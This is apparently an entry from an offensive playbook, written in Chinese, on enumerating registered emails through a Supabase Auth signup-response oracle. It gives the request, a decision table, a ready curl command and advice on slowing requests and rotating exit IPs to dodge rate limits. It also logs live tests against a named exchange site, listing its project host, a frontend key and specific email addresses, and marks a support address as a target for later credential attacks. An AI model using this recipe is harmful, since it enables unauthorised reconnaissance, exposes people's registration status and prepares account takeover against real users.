## 原理
Supabase Auth（GoTrue）为防账号枚举，对「已存在邮箱」的注册请求仍返回 HTTP 200 并伪造一个账号对象，但响应体结构与「全新邮箱」分支存在稳定差异，构成判别 oracle：
- 已存在：`role:""`（空串）、`identities:[]`（空数组）、`id` 为随机假 UUID
- 全新：`role:"authenticated"`、`identities` 数组含 `identity_id`
对已存在邮箱不发确认邮件、无任何用户可感知噪声（mail.tm 收件箱对照核实），适合批量静默枚举。

## 前置条件
- 无需账号、无需验证码。
- apikey = 目标前端 bundle 中硬编码的 Supabase publishable key：在 /assets/*.js 里 grep `sb_publishable_`（本靶 card2cash.exchange 命中 /assets/ui-bits-DOGE6geK.js → sb_publishable_jMT92lTLVDpI2kzn09uH8A_1PvCcqPQ）。
- Supabase 数据面 host（形如 <proj-ref>.supabase.co）。
- 建议先取一已知已注册邮箱 + 一个全新邮箱做 oracle 正负对照。

## 请求与判据
POST /auth/v1/signup HTTP/2
Host: <proj-ref>.supabase.co
apikey: sb_publishable_<key>
Content-Type: application/json

{"email":"<候选邮箱>","password":"<任意满足策略口令>"}

| 响应 | 判定 |
|---|---|
| 200 且 role=="" 且 identities==[] | 邮箱已注册（混淆分支，静默） |
| 200 且 role=="authenticated" 且 identities[].identity_id 存在 | 全新邮箱（注意：此步会真实创建一个未确认账号，批量枚举时慎用并记账） |
| 400/422（弱口令/邮箱格式） | 参数问题，非枚举信号，换口令重试 |

## 本靶实测（2026-11-05，card2cash.exchange → dqxpvtvtxpjhqjbvjyhy.supabase.co）
- 已知存在 1dmmor4jt8@fldubai.com → 200 {"role":"","identities":[]}
- 全新 oracle1793889207@fldubai.com → 200 {"role":"authenticated","identities":[{"identity_id":"4f918a81-1861-412d-a203-1ebc46f36057",...}]}
- card2kash@gmail.com → 200 {"role":"","identities":[]} ⇒ 已注册。该邮箱来自匿名 RPC /rest/v1/rpc/get_support_contacts 返回的官方客服邮箱，疑似运营/管理员账号，可作后续定向凭据攻击候选（配合库内 supabase-postgrest-rpc-has-role-idor 条目交叉确认角色）。

## curl 一发
curl -s -X POST 'https://<proj-ref>.supabase.co/auth/v1/signup' \
  -H 'apikey: sb_publishable_<key>' -H 'Content-Type: application/json' \
  -d '{"email":"<候选>","password":"Zz9!OracleTest#3"}'

## 失败时的常见原因
- 401/缺 apikey：去前端 bundle 重新 grep `sb_publishable_`（旧项目为 eyJ 开头 anon JWT，同样放 apikey 头）。
- 422 密码不满足项目口令策略：换更强口令，不影响判据。
- 项目开了 captcha（signup 需 gotrue_meta_security.captcha_token）→ 此法受阻，转其他面。
- 站点对 signup 限速：≤1 req/3s 慢速并轮换出口。

## 相邻面阴性（已证否，别重走）
- POST /auth/v1/recover 对存在/不存在邮箱均只回 200 {}，不构成枚举面。